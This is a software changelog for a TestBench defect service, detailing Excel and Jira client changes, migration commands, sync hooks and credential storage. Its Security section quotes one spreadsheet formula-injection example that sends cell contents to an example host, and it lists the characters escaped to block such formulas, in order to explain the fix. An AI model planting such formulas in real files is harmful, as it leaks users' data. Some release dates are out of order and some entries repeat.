# Changelog

All notable changes to this project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).
------------------------------------------------

## Unreleased

Brings the Excel client in line with the legacy DMProxy Excel connector it replaces.

### Changed

- Configuration wizard, Excel client: choosing file type `.xls` after answering that
  TestBench may write to the file is reported right at the file type question, with the
  offer to set `readonly = true`. Declining asks for the file type again. Before, the
  combination was only rejected after the last question, and the whole client section was
  asked again.
- Configuration wizard: when editing or removing existing state transitions, each one is
  listed with its states, e.g. `State Transition 1 (NEW → Done)`, so a faulty transition can
  be picked out without scrolling back. Other unnamed list items show their values the same
  way.
- Configuration wizard (`init`, `configure`, `set-credentials`, `set-client-credential`,
  `migrate`): Ctrl+C now ends the wizard at whichever prompt it is pressed, with
  "Configuration cancelled." and exit code 130. Before, an optional field took Ctrl+C as
  an empty answer, printed "Cancelled by user" and went on to the next field.
- Excel client: when a file has defect rows but not one ID matches `id_prefix` and
  `defect_id_digit_numbers`, the read now fails with a general `NO_DEFECT_FOUND` error
  naming the expected format. Before, each row was only skipped with an `IMPORT_ERROR`, so a
  synchronization with mismatched ID settings looked successful while it imported nothing.
- Excel client: project folders the service may not read - or, unless the project is
  read-only, write to - are no longer offered as projects, as with the legacy connector. A
  folder left out is named in the log.
- Excel client, for code using the configuration models: `UserDefiendAttributes` is
  renamed to `UserDefinedAttributeConfig`. The global configuration and `ProjectConfig`
  take aliases and descriptions from one table, so every legacy spelling works in both.
- `migrate` is now a command group so it can carry subcommands. Its existing
  form is unchanged — `migrate --from legacy.conf --path config.toml` still
  converts a legacy configuration exactly as before.
- `start` no longer prints Sanic's startup box. The banner is followed by log lines naming
  the reader, where it reads from (with `[read-only]` or `[read-only (.xls)]` for an Excel
  source), the file it is configured in, and the Python version and platform.
- Excel client: a write now touches only the row it is about. Creating a defect appends a
  row, updating one writes that row's mapped cells, deleting one clears or removes the
  whole row (see `delete_mode` below).
  Before, every mapped column of every row was rewritten as text, which turned the dates
  and numbers of an entire workbook into strings on the first defect created.
- Excel client: the changed file is written next to the original and then put in its place
  in one step, so a failed write — the workbook being open in Excel, for instance — leaves
  the file as it was.
- Excel client: a timestamp without a time zone is read and written as the local time of
  the machine running the service, as the legacy connector did, instead of as UTC. In an
  `.xlsx` file the last-edited value is written as a real date cell. Coming from 0.4.0,
  whose timestamps were UTC, run one full synchronization after the upgrade: until then the
  times written by 0.4.0 are off by the machine's UTC offset, and changes can be missed.
- Excel client: a delete empties the defect's row in an `.xlsx` workbook and leaves it in
  place, instead of taking it out. openpyxl moved the rows below up without adjusting
  formulas, merged cells or anything else referring to them. `delete_mode = "remove"`
  (legacy spelling `deleteMode`, also per project) keeps the old behaviour. Delimited files
  still lose the row. An empty row in such a workbook is no longer reported on every sync.
- **Breaking:** `simple_date_format` is translated as a whole Java `SimpleDateFormat`
  pattern: `M`, `MMM`, `MMMM`, `d`, `EEE`, `a`, `SSS` and quoted text `'...'` now work for
  reading, writing and the Excel cell format alike. A letter without a translation stops the
  service at startup; before, it was written into every date as it stood.
- Excel client: `DEFECT_NOT_FOUND` on update and delete is a warning, as TestBench's
  connector knows it, instead of an error.
- Excel client: the detail view of a defect whose ID several rows use answers `409` and
  names the rows, instead of `404`. A row that is not imported - an invalid status, say -
  answers `422` with the reason and the row number.
- Excel client: a real date cell in the last-edited column keeps its time of day. With a
  date-only `simple_date_format` such as `dd.MM.yyyy` the time used to be cut off, so a
  change made later on the day of the last sync looked older than the sync.
- Excel client: a control field keeps the name it is configured with. `class` is no longer
  renamed to `classification`; a sync attribute `class` or `classification` reaches the
  field under either name, so TestBench projects set up against the legacy connector keep
  working.
- Excel client: a status change that no configured transition allows is reported as an
  `INVALID_ATTRIBUTES` error instead of an `INSERT_WARNING`. The update was already
  refused; as a warning it could pass for published.
- Excel client: a boolean attribute cell that matches neither `trueValue` nor `falseValue`
  is no longer read as `false`. The attribute is left out of that defect with a warning,
  and the cell is left alone when other defects are written.
- Sync hooks: a hook can be a command line with its own arguments, and the Excel client
  replaces `%1` with the path of the project's defect file — the form the legacy connector
  used. A bare script path still receives the project name and the sync type. `%1` is
  replaced inside an argument too (`--file=%1`).
- **Breaking:** a failed sync hook now fails the sync. `sync/before` and `sync/after`
  answer `424 Failed Dependency` with the errors in `protocol`, instead of `200` with the
  errors in the protocol. TestBench took the `200` for success and synced against a defect
  file that the pre-sync hook had not checked out or refreshed. Applies to all clients.
- **Breaking (security):** the Excel client refuses sync hooks from a `<Project>.properties`
  file in the data folder. Requests for that project fail until the `presync.*` or
  `postsync.*` keys are moved to `[…projects.<name>.commands]` in the service configuration.
  Whoever could write to the data folder could otherwise run a script under the service
  account.
- Sync hooks: the Excel client looks up the defect file only when a hook asks for it with
  `%1`. A project folder it cannot read no longer fails `sync/before` and `sync/after`
  with an HTTP 500.
- **Breaking:** `.xls` workbooks can only be read, and the Excel client now insists that
  this is a decision. `file_type = ".xls"` needs `readonly = true`, set globally or for the
  project; without it, or with `readonly = false`, the service does not start. A
  `<Project>.properties` that switches a project to `.xls` fails that project's requests
  with the same message. Before, such a project synced while every create and update failed
  one defect at a time, and TestBench's changes never reached Excel. The startup log and
  banner show the source as `read-only (.xls)`.
- **Breaking:** `file_type` only accepts `.xlsx`, `.xls`, `.csv`, `.tsv` and `.txt`.
- **Breaking:** `migrate` no longer makes an Excel configuration read-only when the legacy
  file says nothing about writing — the legacy connector always wrote. It asks, or takes
  `--readonly true|false`. For `.xls` it asks whether to keep the workbooks read-only or to
  convert them to `.xlsx` (`--xls-mode readonly|convert`). Without a terminal and without
  the option, it stops and names the option. A Jira `.conf` still defaults to read-only.
- `migrate workbook` takes `--config` to switch `file_type` to `.xlsx` in the configuration
  and in the `<Project>.properties` files beside the workbooks, editing only that line. It
  then renames each converted `.xls` to `.xls.bak`. Nothing is switched or renamed if a
  workbook fails. The command ends with a list of what is still to do by hand.
- Excel client: a `<Project>.properties` file may spell `readonly` as `readOnly`, as the
  legacy connector did. Before, that spelling was ignored for a project.
- **Breaking:** the Excel client skips a row with an `IMPORT_ERROR`, as the legacy connector
  did, when its ID is not `id_prefix` followed by exactly `defect_id_digit_numbers` digits,
  when a control field holds a value outside its `values` or nothing, or when the
  last-edited cell is empty or holds no date. Before, such rows reached TestBench, an
  unusable last-edited date replaced by the current time so the row won over every change
  made in TestBench. An ID numbered below `defect_id_starting_value` is imported with a
  warning.
- **Breaking:** a create or update that leaves a required text attribute empty — `required`
  in the configuration, or a must field in TestBench — is refused with `INVALID_ATTRIBUTES`.
  An attribute that is not configured is reported with a warning; the rest of the defect is
  still written.
- A read and a sync hook without a command no longer put a success entry keyed by the
  project into the protocol, and a file without defects is no longer an error. TestBench
  lists every protocol key as a defect, so the project showed up as one.

### Added

- Excel client: `system_version` (legacy `systemVersion`, now carried over by `migrate`).
  When set, TestBench describes the system as `<system_name> - <system_version>`, as with
  the legacy connector.
- Excel client: creating a defect past the last row of an `.xlsx` worksheet (1 048 576)
  fails with an error instead of writing a workbook Excel cannot open, and the last 36 rows
  add a warning - the margin the legacy connector used for `.xls`.
- **`migrate workbook`** — a new subcommand that converts legacy `.xls` defect
  workbooks into `.xlsx`. The Excel client reads `.xls` but refuses to write to
  it, so a defect can only be created or updated once the workbook has been
  converted. Pass a single file or a folder, which is searched recursively; each
  workbook is written as an `.xlsx` beside the original, leaving the `.xls`
  untouched. A workbook whose `.xlsx` already exists is skipped rather than
  overwritten, so re-running over a folder is safe, and one workbook Excel
  cannot open no longer stops the rest of the batch. The conversion drives an
  installed Microsoft Excel through COM automation so that formatting, column
  widths and formulas survive, and therefore requires Windows with Excel and the
  new optional extra: `pip install "testbench-defect-service[convert]"`.
- Excel client: the legacy keys `presync.<type>.command` / `postsync.<type>.command` and
  `status.controlfield.name` are read, from a `.properties` file and by `migrate`.
- Excel client: creating a defect fails with an error when the next number no longer fits
  into `defect_id_digit_numbers`, instead of handing out a longer ID.
- Excel client: `escape_formulas` (default `true`). See Security.
- Sync hooks: `commands.timeout_seconds` (default 600). A hook still running then is
  stopped together with every process it started, and the sync fails.
- Sync hooks: what a hook prints to stdout and stderr is written to the log, shortened to
  4000 characters per stream.

### Fixed

- Excel client: a project can no longer switch change timestamps on or off by overriding
  `lastedit_column_no` with or against `0`. TestBench asks once for the whole client whether
  defects carry timestamps, so such a project either had its dates ignored or got the current
  time on every sync, which won over every change made in TestBench. A `[projects.<name>]`
  block doing so is rejected at startup, a `<Project>.properties` file when it is read.
- Excel client: the default `attributes` no longer list `isOpen`, a field the client never
  produces. The default is now `["title", "status"]`.
- Excel client documentation: omitting `worksheet_name` uses the first visible sheet without
  a warning; only a missing or hidden named sheet is warned about.
- Excel client: an update no longer cuts text longer than 255 characters in the file. Such
  text reaches TestBench shortened to 252 characters plus `...`; sent back unchanged, it
  used to replace the full text in the cell.
- `.properties` files are read the way `java.util.Properties` read them, by `migrate` and by
  the service alike. `migrate` had its own parser: it ignored `\` escapes, so
  `C:\\scripts\\export.bat` migrated as written while the service read
  `C:\scripts\export.bat`. It also read UTF-8 and stopped with a traceback on an
  ISO-8859-1 umlaut. The service read in the system's encoding. Both now read ISO-8859-1,
  as Java did, unless the file is valid UTF-8.
- Excel client: `controlFields` and `<field>.value` are split at `separator`, as the
  legacy connector split them. With `separator=;` there were silently no control fields.
- Excel client: a control field listed in `controlFields` without `<field>.columnNo` is an
  error that names it, at startup and in `migrate`. It used to disappear without a word.
- Excel client: legacy transitions between states with a `-` in their name
  (`In-Progress-Done`) are read correctly. A value that fits no pair of states, or more
  than one, is an error instead of being skipped or split at the first `-`.

- Excel client: in a `.csv`, `.tsv` or `.txt` file, a blank line no longer makes an update
  or delete hit the wrong defect. With data from line 3 and line 2 blank, deleting the
  first defect deleted the second one. Blank lines now count as lines everywhere, as they
  do in `.xlsx` files, and every write keeps them instead of removing all blank lines from
  the file. A short row keeps its length and the file keeps its line endings.
  If a file has blank lines above the header, `defects_data_header_line` and
  `defects_data_starting_line` must now count them.
- Excel client: a control field with an empty `values` list accepts any value, as in the
  legacy connector. Before, every create and update was rejected.
- Excel client: a boolean attribute cell matches `trueValue` / `falseValue` regardless of
  case and surrounding spaces, and a real Excel `TRUE` / `FALSE` cell is read as such. A
  cell such as `Yes` used to be reported as unknown when the label was `yes`.
- Excel client: an attribute that TestBench sends without a value no longer clears its
  cell on update. An empty value still clears it.
- Excel client: in an `.xlsx` file, a plain number written to a numeric column stays a
  number instead of becoming text that Excel flags and does not sum.
- Excel client: boolean attributes without `trueValue` / `falseValue` now use `true` /
  `false` as documented. Before, `true` was written as an empty cell and every cell was
  read as `false`.
- Excel client: existing IDs are recognised across whitespace between prefix and number,
  so a file numbered `Bug 0117` no longer starts over at 1 when the prefix is `Bug`.
- `migrate`: the trailing space of `defect.id.prefix=Bug ` survives the conversion.
  Trimmed, the defect after `Bug 0117` was created as `Bug0118`.
- `migrate`: sync commands and `status.controlfield.name` are carried over instead of
  being reported as lost.

### Security

- Excel client: a value from TestBench is no longer written to Excel as a formula
  (CWE-1236). Before, a title such as `=HYPERLINK("http://example.com/?"&B5)` became a
  live formula that could send the content of other cells away.
  - In `.xlsx` files, text values are stored as text cells, unchanged.
  - In `.csv`, `.tsv` and `.txt` files, a value starting with `=`, `+`, `-`, `@`, a tab
    or a carriage return gets a leading `'`, unless it is a number. The `'` is removed
    again when the file is read. Switch this off with `escape_formulas = false`.
- Excel client: a write keeps the permissions of the defect file. Every write replaces
  the file with a new one, and that file used to get the default permissions of its
  folder. A workbook only one group could read became readable to everyone, and the
  testers could no longer save it.
  - On Windows the ACL is kept.
  - On Linux and macOS the mode bits are kept, and so are the owner and group where the
    service may set them.
  - If the defect file is a symlink, the file it points to is updated; the link is no
    longer turned into a plain copy.

---

## [0.4.0][0.4.0] - 2026-08-21

### Added

- **Excel client** — a new backend that reads and writes defects directly from
  spreadsheet and delimited files (`.xlsx`, `.xls`, `.csv`, `.tsv`, `.txt`)
  instead of from a defect tracker. Each project is a subdirectory under
  `excel_file_path`, one row is one defect, and every defect field is mapped to a
  1-based column number — so a spreadsheet that is already in use can be
  synchronized without changing its layout. The client is optional: install it
  with `pip install "testbench-defect-service[excel]"`. It is not bundled in the
  ready-to-use executable, and the service refuses to start if it is configured
  without the extra. Legacy `.xls` files are read-only; set `readonly = true` for
  those projects.
- Excel client: control fields (status, priority, classification, …) that carry
  their own allowed values and transition rules, so an invalid status change is
  rejected before it is written to the file.
- Excel client: user-defined attributes mapped to their own columns, including
  boolean columns with configurable true/false values.
- Excel client: defect IDs generated with a configurable prefix, starting value
  and zero padding. Duplicate or ambiguous IDs in a file are reported instead of
  a row being picked silently.
- Excel client: write buffering, and file locking so that two concurrent
  synchronizations cannot corrupt a file another writer holds.
- Excel client: per-project overrides, either as `[projects.<name>]` sections in
  `config.toml` or as a `<Project>.properties` file placed beside the project's
  data.
- Excel client: pre- and post-sync command hooks, matching those of the Jira and
  JSONL clients.
- Excel client: legacy DMProxy `.properties` files are read directly, so an
  existing connector configuration can be pointed at instead of rewritten.
- `migrate` command to convert a legacy `.conf` (Jira) or `.properties` (Excel)
  wrapper configuration into a TOML configuration file. The converted values are
  validated against the client models, the authentication settings and service
  credentials the legacy formats never carried are asked for interactively, and an
  existing configuration file is backed up before being replaced.

### Fixed

- A defect that could not be created in Jira no longer aborts the whole
  synchronization. The response carried `value: ""` on failure, which TestBench
  read as a successful creation with an empty ID and rejected with its non-empty
  ID assertion. The field is now `null` when no defect was created.
- The Jira legacy-configuration prompts no longer restart forever. The server URL was
  missing from the prompted field set while the collected answers were validated
  against the whole `JiraDefectClientConfig`, in which it is the only required field,
  so validation always failed with `server_url: Field required` and the wizard's retry
  loop could never terminate. The server URL is now prompted for and pre-filled from
  the legacy `jira.baseUri` entry.
- An empty row in an Excel or delimited defect file no longer fails the whole
  file. Empty rows are skipped with a single import warning per synchronization
  and are preserved in the file when defects are created, updated or deleted.
- Blank boolean UDF cells are reported as unset instead of being coerced to the
  configured `falseValue`.

---

## [0.3.3][0.3.3] 10.12.2026

### Added

- Jira credentials can be read from secret files: every credential environment variable
  (`JIRA_PASSWORD`, `JIRA_BEARER_TOKEN`, `JIRA_OAUTH2_CLIENT_SECRET`,
  `JIRA_OAUTH1_ACCESS_TOKEN`, `JIRA_OAUTH1_ACCESS_TOKEN_SECRET`, `JIRA_OAUTH1_KEY_CERT`)
  accepts a `<VARIABLE>_FILE` variant naming a file that holds the value.
- Jira credentials can be stored encrypted on Windows: every credential environment
  variable accepts a `<VARIABLE>_DPAPI` variant holding the value encrypted with the
  Windows Data Protection API (DPAPI). On Windows the configuration wizard asks whether
  to store credentials encrypted for the current user, encrypted for the machine, or as
  plain text.
- `set-client-credential` CLI command to set or replace a client credential in `.env`
  (plain text or DPAPI-encrypted), e.g. to rotate the Jira password.
- Jira: per-TestBench-project defect JQL. A new `itb_projects` table, keyed by the
  TestBench project name, sets a `defect_jql` that takes precedence over the Jira project
  and the global `defect_jql`. Useful when several TestBench projects sync against the
  same Jira project but need to see different issues.
- Migration page in the documentation: the procedure for migrating from the legacy
  Defect Service moved there from TestBench Integration, and it describes how to move
  Jira credentials out of `config.toml`.

### Changed

- The configuration wizard stores every Jira credential in `.env` instead of
  `config.toml`, and moves credentials found in an existing `config.toml` into `.env`.
- A credential set in the environment or a `_FILE` now overrides the value in
  `config.toml`; a credential found in `config.toml` logs a warning at start.
- The service refuses to start when a `_FILE` cannot be read or is empty, when a `_DPAPI`
  value cannot be decrypted, or when more than one of `<VARIABLE>`, `<VARIABLE>_FILE` and
  `<VARIABLE>_DPAPI` is set. The message names the variable (and the file path), never
  the value.
- `.env` is now looked up from the working directory first (then the installation
  directory as before).
- The wizard no longer pre-fills an existing credential into the masked prompt: press
  Enter to keep it, or type a new value to replace it.
- Re-running the wizard with a credential supplied through `<VARIABLE>_FILE` keeps the
  other existing settings as prompt defaults.
- The wizard asks for the OAuth2 refresh token with a masked prompt.

### Fixed

- Jira: `projects.<name>.defect_jql` was ignored when fetching defects and the global
  `defect_jql` was always used. The per-project value is honoured now.
- Jira: a rejected login that Jira answered with an HTML error page put that page twice
  into the error message. Connection failures now carry a one-line reason: the page's
  `<title>` for an HTML response, otherwise the first line of the error text (at most
  200 characters).
- The service failed to start with `Route already registered: docs/openapi.json [GET]`
  when an installation upgraded in place still had the old `sanic-ext` package
  installed. Sanic no longer loads `sanic-ext` automatically.

### Security

- `.env` and the OAuth2 token cache (`tmp/oauth2_tokens.toml`) are created readable and
  writable by the owner only on Linux and macOS.

---

## [0.3.2][0.3.2] 23.11.2026

### Added

- Support for Python 3.14 and 3.15.

### Changed

- Python 3.11 is now the minimum supported version.

### Fixed

- Installing with pip on Python 3.15 for Windows failed without Microsoft C++
  Build Tools, because PyYAML has no Python 3.15 wheel and its source build needs
  a C compiler. PyYAML is no longer a dependency: the Swagger UI and OpenAPI spec
  under `/docs` are now served by the service itself instead of `sanic-ext`, and
  `pre-commit` (which needs PyYAML) is left out of the `dev` extra on Python 3.15.
  Install it separately there, for example with `pipx install pre-commit`.

### Removed

- Support for Python 3.10.
- The `sanic-ext` dependency, including its automatic `HEAD`/`OPTIONS` handlers.
- The `tomli` dependency: the service uses `tomllib` from the standard library.

---

## [0.3.1][0.3.1] 11.11.2026

### Fixed

- Jira: creating or updating an issue wrote every user-defined field the defect
  carried, including fields not configured for synchronization in TestBench. Only
  the user-defined fields configured for synchronization are written now.
- Jira: a defect without a title or description was synced with the literal text
  `None` as the Jira summary or description. Both now map to an empty string.

---

## [0.3.0][0.3.0] 30.07.2026

### Added

- OAuth2 2LO (service account) authentication for the Jira backend, using the
  `client_credentials` grant. The access token is minted from the client
  id/secret alone — no refresh token, no user authorization — and kept in memory
  (re-minted on expiry, never written to disk).
- Jira: OAuth 2.0 3LO support for Jira Data Center — automatic Data Center
  detection, token requests against `{server_url}/rest/oauth2/1.0/token`
  (form-encoded, PKCE authorization-code exchange in the setup wizard), and
  API requests sent directly to the configured server URL instead of the
  Atlassian gateway.
- Jira: OAuth 2.0 2LO (client_credentials) support for Jira Data Center —
  tokens are minted directly from `{server_url}/rest/oauth2/1.0/token`
  (form-encoded) when no Atlassian Cloud ID is found. Note that vanilla Jira
  Data Center only offers authorization-code flows; the instance must provide
  the `client_credentials` grant (e.g. via a marketplace app).
- Jira: the short `auth_type` values `"oauth2 2LO"` and `"oauth2 3LO"` are
  accepted as aliases for the descriptive long forms.

### Changed

- Split the Jira `auth_type` OAuth2 option into
  `"oauth2 2LO (service account)"` and `"oauth2 3LO (user account)"` (previously
  a single `"oauth2"` value), and updated the client, wizard, and validation to
  recognize both flows.
- OAuth2 access tokens are now held in memory only and are never written to
  `tmp/oauth2_tokens.toml`. Only the 3LO refresh token is persisted to disk.
- Split the Jira `auth_type` OAuth2 option into
  `"oauth2 2LO (service account)"` and `"oauth2 3LO (user account)"` (previously
  a single `"oauth2"` value), and updated the client, wizard, and validation to
  recognize both flows.
- OAuth2 access tokens are now held in memory only and are never written to
  `tmp/oauth2_tokens.toml`. Only the 3LO refresh token is persisted to disk.

---

## [0.2.0][0.2.0] - 2026-07-27

### Added

- OAuth2 authentication support for the Jira backend, including client ID/secret
  configuration, refresh token handling, and token cache management.
- Setup wizard for retrieving and storing Jira OAuth2 tokens during
  configuration.
- Extended defect creation via `create_extended_defect_from_issue`.
- `site_url` parameter for defect creation to generate correct permalinks and
  attachment URLs.
- Reporter field mapping when creating and updating Jira issues.
- Migration procedure and documentation for transitioning from the previous
  Defect Service architecture (including reuse of existing DMProxy configuration
  values).
- Troubleshooting guidance for Jira synchronization issues related to
  permissions.

### Changed

- Refactored error handling in `JiraDefectClient`; introduced
  `JiraConnectionError` to preserve HTTP status codes and improve error
  messaging.
- OAuth2 client ID and secret are now required; runtime client credentials can
  override cached token values.
- Renamed `fetch_all_custom_fields` to `get_all_project_fields` for clarity.
- `fetch_project_issue_fields` now falls back to the `createmeta` endpoint for
  improved reliability.
- Default name in `JiraDefectClientConfig` changed to `DefectService`.
- Documentation clarifications, formatting, and consistency improvements.

### Removed

- Deprecated `_connect_old` method from `JiraClient`.
- Control fields from defect mapping, streamlining the mapping logic.
- Duplicate attributes.

## [0.1.0][0.1.0] - 2026-04-20

### Added

- Initial release of TestBench Defect Service.
- REST API for managing defects backed by Jira or JSONL (file-based) clients.
- Interactive configuration wizard (`testbench-defect-service init`).
- HTTP Basic Authentication for API access.
- OpenAPI / Swagger UI documentation served at `/docs`.
- Pre/post sync command hooks.
- Support for multiple projects from a single service instance.
- CLI entry point (`testbench-defect-service`) with `init`, `start`, and `set-credentials` commands.
- `jira` optional dependency group for Jira backend support.

[0.4.0]: https://github.com/imbus/testbench-defect-service/releases/tag/v0.4.0
[0.3.3]: https://github.com/imbus/testbench-defect-service/releases/tag/v0.3.3
[0.3.2]: https://github.com/imbus/testbench-defect-service/releases/tag/v0.3.2
[0.3.1]: https://github.com/imbus/testbench-defect-service/releases/tag/v0.3.1
[0.3.0]: https://github.com/imbus/testbench-defect-service/releases/tag/v0.3.0
[0.2.0]: https://github.com/imbus/testbench-defect-service/releases/tag/v0.2.0
[0.1.0]: https://github.com/imbus/testbench-defect-service/releases/tag/v0.1.0
